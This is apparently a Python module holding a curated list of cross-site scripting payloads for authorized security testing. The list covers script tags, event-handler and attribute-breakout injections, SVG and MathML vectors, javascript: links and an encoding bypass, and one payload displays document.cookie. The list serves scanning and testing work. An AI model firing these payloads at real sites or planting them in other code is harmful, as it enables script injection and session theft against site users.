"""
Curated XSS payloads for authorized security testing.
Prioritised for visual detectability — most produce an alert box or visible DOM change.
"""

XSS_PAYLOADS: list[str] = [
    # --- Basic script injection ---
    "<script>alert('XSS')</script>",
    "<script>alert(document.domain)</script>",
    "<script>alert(document.cookie)</script>",

    # --- Event handler injection ---
    "<img src=x onerror=alert('XSS')>",
    "<img src=\"x\" onerror=\"alert(document.domain)\">",
    "<body onload=alert('XSS')>",
    "<input autofocus onfocus=alert('XSS')>",
    "<details open ontoggle=alert('XSS')>",
    "<marquee onstart=alert('XSS')>XSS</marquee>",

    # --- Attribute breakout ---
    "\"><script>alert('XSS')</script>",
    "'><script>alert('XSS')</script>",
    "\"><img src=x onerror=alert(1)>",
    "\"><svg onload=alert('XSS')>",

    # --- SVG / MathML vectors ---
    "<svg><script>alert('XSS')</script></svg>",
    "<svg/onload=alert('XSS')>",
    "<math><mtext></table></math><img src=x onerror=alert('XSS')>",

    # --- Protocol handlers ---
    "<a href=\"javascript:alert('XSS')\">click me</a>",
    "<iframe src=\"javascript:alert('XSS')\"></iframe>",
    "<object data=\"javascript:alert('XSS')\"></object>",

    # --- Encoding bypass ---
    "<script>alert(String.fromCharCode(88,83,83))</script>",
]
